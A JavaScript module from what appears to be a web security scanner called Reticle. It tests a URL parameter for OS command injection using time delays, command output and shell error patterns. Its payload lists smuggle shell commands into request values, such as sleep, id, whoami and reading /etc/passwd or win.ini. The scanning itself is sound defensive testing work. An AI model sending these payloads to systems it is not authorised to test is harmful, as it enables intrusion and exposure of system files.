/**
 * Reticle - OS Command Injection Detection
 * Tests parameters for command injection by injecting time-delay and
 * output-based payloads, then analyzing responses for indicators.
 */

const CmdInjection = (() => {
  let _running = false;
  let _aborted = false;

  // Time-delay payloads (cross-platform)
  const DELAY_PAYLOADS = [
    { payload: "; sleep 5", os: "unix", delay: 5 },
    { payload: "| sleep 5", os: "unix", delay: 5 },
    { payload: "|| sleep 5", os: "unix", delay: 5 },
    { payload: "& sleep 5", os: "unix", delay: 5 },
    { payload: "`sleep 5`", os: "unix", delay: 5 },
    { payload: "$(sleep 5)", os: "unix", delay: 5 },
    { payload: "%0asleep 5", os: "unix", delay: 5 },
    { payload: "& ping -c 5 127.0.0.1 &", os: "unix", delay: 5 },
    { payload: "| ping -n 5 127.0.0.1", os: "windows", delay: 5 },
    { payload: "& ping -n 5 127.0.0.1 &", os: "windows", delay: 5 },
    { payload: "|| ping -n 5 127.0.0.1", os: "windows", delay: 5 },
    { payload: "& timeout /t 5", os: "windows", delay: 5 },
  ];

  // Output-based payloads (look for known output in response)
  const OUTPUT_PAYLOADS = [
    { payload: "; id", os: "unix", pattern: /uid=\d+/i },
    { payload: "| id", os: "unix", pattern: /uid=\d+/i },
    { payload: "|| id", os: "unix", pattern: /uid=\d+/i },
    { payload: "`id`", os: "unix", pattern: /uid=\d+/i },
    { payload: "$(id)", os: "unix", pattern: /uid=\d+/i },
    { payload: "; whoami", os: "unix", pattern: /^[a-z_][a-z0-9_-]*$/m },
    { payload: "| whoami", os: "unix", pattern: /^[a-z_][a-z0-9_-]*$/m },
    { payload: "$(whoami)", os: "unix", pattern: /^[a-z_][a-z0-9_-]*$/m },
    { payload: "; cat /etc/passwd", os: "unix", pattern: /root:.*:0:0/ },
    { payload: "| cat /etc/passwd", os: "unix", pattern: /root:.*:0:0/ },
    { payload: "| type C:\\Windows\\win.ini", os: "windows", pattern: /\[fonts\]/i },
    { payload: "& type C:\\Windows\\win.ini", os: "windows", pattern: /\[fonts\]/i },
    { payload: "| dir", os: "windows", pattern: /Directory of/i },
    { payload: "; echo rctl_cmd_7x3", os: "unix", pattern: /rctl_cmd_7x3/ },
    { payload: "| echo rctl_cmd_7x3", os: "unix", pattern: /rctl_cmd_7x3/ },
    { payload: "& echo rctl_cmd_7x3", os: "both", pattern: /rctl_cmd_7x3/ },
    { payload: "$(echo rctl_cmd_7x3)", os: "unix", pattern: /rctl_cmd_7x3/ },
  ];

  // Error indicators that suggest command context
  const ERROR_PATTERNS = [
    /sh: .+: not found/i,
    /bash: .+: command not found/i,
    /\'[^']+\' is not recognized/i,
    /cannot execute/i,
    /Permission denied/i,
    /syntax error near unexpected token/i,
    /missing operand/i,
  ];

  /**
   * Test a parameter for OS command injection.
   */
  async function testParameter(baseUrl, paramName, options = {}) {
    _running = true;
    _aborted = false;

    const results = {
      parameter: paramName,
      url: baseUrl,
      vulnerable: false,
      findings: [],
      tests: [],
    };

    // Get baseline timing
    const baseline = await getBaselineTiming(baseUrl, 3);
    if (_aborted) { _running = false; return results; }

    const threshold = baseline.mean + 4000; // 4s above baseline = likely delay

    // Test time-based payloads
    for (const entry of DELAY_PAYLOADS) {
      if (_aborted) break;

      const url = new URL(baseUrl);
      url.searchParams.set(paramName, entry.payload);

      const start = performance.now();
      try {
        await fetch(url.toString(), {
          credentials: "include",
          signal: AbortSignal.timeout(15000),
        });
      } catch (e) {}
      const duration = performance.now() - start;

      const delayDetected = duration >= threshold;
      const test = {
        type: "time-delay",
        payload: entry.payload,
        os: entry.os,
        duration: Math.round(duration),
        baseline: Math.round(baseline.mean),
        delayDetected,
      };
      results.tests.push(test);

      if (delayDetected) {
        // Confirm with a second attempt
        await sleep(500);
        const confirmStart = performance.now();
        try {
          await fetch(url.toString(), { credentials: "include", signal: AbortSignal.timeout(15000) });
        } catch (e) {}
        const confirmDuration = performance.now() - confirmStart;

        if (confirmDuration >= threshold) {
          test.confirmed = true;
          results.vulnerable = true;
          results.findings.push({
            severity: "critical",
            category: "OS Command Injection",
            title: `Command injection via time delay in parameter: ${paramName}`,
            description: `Injecting a sleep/delay command caused a measurable response delay, confirmed with repeated testing.`,
            url: baseUrl,
            evidence: `Payload: ${entry.payload}\nBaseline: ${Math.round(baseline.mean)}ms\nInjected: ${Math.round(duration)}ms, ${Math.round(confirmDuration)}ms\nOS: ${entry.os}`,
            module: "injection-cmd",
          });
          break;
        }
      }

      await sleep(300);
    }

    // Test output-based payloads
    if (!results.vulnerable && !_aborted) {
      // Get baseline response for comparison
      const baseResp = await fetchBody(baseUrl);

      for (const entry of OUTPUT_PAYLOADS) {
        if (_aborted) break;

        const url = new URL(baseUrl);
        url.searchParams.set(paramName, entry.payload);

        const body = await fetchBody(url.toString());
        if (!body) continue;

        const test = { type: "output", payload: entry.payload, os: entry.os, matched: false };

        // Check if output pattern appears in response but NOT in baseline
        if (entry.pattern.test(body) && !entry.pattern.test(baseResp || "")) {
          test.matched = true;
          results.vulnerable = true;
          results.findings.push({
            severity: "critical",
            category: "OS Command Injection",
            title: `Command injection with output in parameter: ${paramName}`,
            description: `Command output detected in response after injecting OS command.`,
            url: baseUrl,
            evidence: `Payload: ${entry.payload}\nPattern matched: ${entry.pattern}\nOS: ${entry.os}`,
            module: "injection-cmd",
          });
          results.tests.push(test);
          break;
        }

        // Check for error messages indicating command context
        for (const errPattern of ERROR_PATTERNS) {
          if (errPattern.test(body) && !errPattern.test(baseResp || "")) {
            test.errorIndicator = true;
            results.findings.push({
              severity: "high",
              category: "OS Command Injection",
              title: `Command error triggered in parameter: ${paramName}`,
              description: `Shell error message detected in response, suggesting input reaches a command execution context.`,
              url: baseUrl,
              evidence: `Payload: ${entry.payload}\nError pattern: ${errPattern}`,
              module: "injection-cmd",
            });
            break;
          }
        }

        results.tests.push(test);
        await sleep(200);
      }
    }

    _running = false;
    return results;
  }

  async function getBaselineTiming(url, samples) {
    const times = [];
    for (let i = 0; i < samples; i++) {
      const start = performance.now();
      try { await fetch(url, { credentials: "include" }); } catch (e) {}
      times.push(performance.now() - start);
      if (i < samples - 1) await sleep(200);
    }
    const mean = times.reduce((a, b) => a + b, 0) / times.length;
    return { mean, times };
  }

  async function fetchBody(url) {
    try {
      const resp = await fetch(url, { credentials: "include", signal: AbortSignal.timeout(10000) });
      return await resp.text();
    } catch (e) {
      return null;
    }
  }

  function isRunning() { return _running; }
  function abort() { _aborted = true; }
  function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

  return { testParameter, isRunning, abort };
})();
